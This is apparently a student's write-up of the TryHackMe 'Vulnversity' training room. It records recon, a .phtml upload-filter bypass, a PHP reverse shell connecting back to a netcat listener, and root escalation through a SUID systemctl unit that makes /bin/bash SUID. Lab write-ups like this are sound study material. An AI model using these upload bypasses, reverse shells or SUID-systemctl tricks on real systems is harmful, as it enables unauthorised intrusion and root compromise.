# Vulnversity

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Link:** https://tryhackme.com/room/vulnversity
- **Plan phase:** Phase 1 — Linux + Web fundamentals
- **Date:** 2026-12-11
- **Time spent:** ~2h

## SUMMARY
Linux web box running a server on a non-standard port (3333). An upload form under /internal/ filters .php but allows .phtml, which Apache still executes as PHP. Uploading a PHP reverse shell gives a www-data shell. A SUID bit on /bin/systemctl allows creating a malicious systemd service that runs as root (GTFOBins), used to make /bin/bash SUID and spawn a root shell.

## RECON

```bash
nmap -sC -sV <IP>
```

**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd | |
| 22 | SSH | OpenSSH | |
| 139/445 | SMB | Samba | |
| 3333 | HTTP | Apache | Web app (non-standard port) |

## ENUMERATION
Directory brute forcing on the web app (port 3333):
```bash
gobuster dir -u http://<IP>:3333 -w /usr/share/wordlists/dirb/common.txt
```
- `/internal/` → file upload form

Tested blocked vs allowed extensions. `.php` is blocked; **`.phtml` is allowed** and still executed as PHP.

## INITIAL ACCESS (FOOTHOLD)
Prepared a PHP reverse shell as `php-reverse-shell.phtml` with `$ip` = attacker (tun0) IP and `$port` = 4444.

```bash
nc -lvnp 4444                 # listener on attacker
# upload php-reverse-shell.phtml via /internal/
# trigger: http://<IP>:3333/internal/uploads/php-reverse-shell.phtml
```
Shell obtained as **www-data**.

## PRIVILEGE ESCALATION
Searched for SUID binaries:
```bash
find / -perm -4000 2>/dev/null
# /bin/systemctl  <-- anomaly (should not be SUID)
```
systemctl SUID → GTFOBins. Created a service that makes bash SUID, then started it (enable failed, used start):
```bash
echo '[Service]' > /tmp/root.service
echo 'Type=oneshot' >> /tmp/root.service
echo 'ExecStart=/bin/bash -c "chmod +s /bin/bash"' >> /tmp/root.service
systemctl link /tmp/root.service
systemctl start root.service          # start by unit NAME, not path
```
Then:
```bash
/bin/bash -p
id            # euid=0(root)
cat /root/root.txt
```

## FLAGS
- [x] user → /home/bill/user.txt
- [x] root → /root/root.txt

## LESSONS LEARNED
- New technique or tool: SUID privesc via systemctl — create a systemd service (GTFOBins) that runs a command as root; different from the "spawn shell" pattern (vim/less).
- Mistakes to avoid next time:
  - Reverse shell `$ip` must be the ATTACKER IP (tun0), not the target.
  - In a raw shell, multi-line paste breaks → upgrade with `python3 -c 'import pty;pty.spawn("/bin/bash")'` and build files with multiple `echo >>` (no backslash issues).
  - After `systemctl link`, start by unit NAME (`systemctl start root.service`), not by path. If `enable --now` fails, use `start`.
- Add to Obsidian notes: SUID/sudo binary → GTFOBins → pick section (SUID/Sudo) → adapt ExecStart/command.

## REFERENCES
- https://tryhackme.com/room/vulnversity
- https://gtfobins.github.io/gtfobins/systemctl/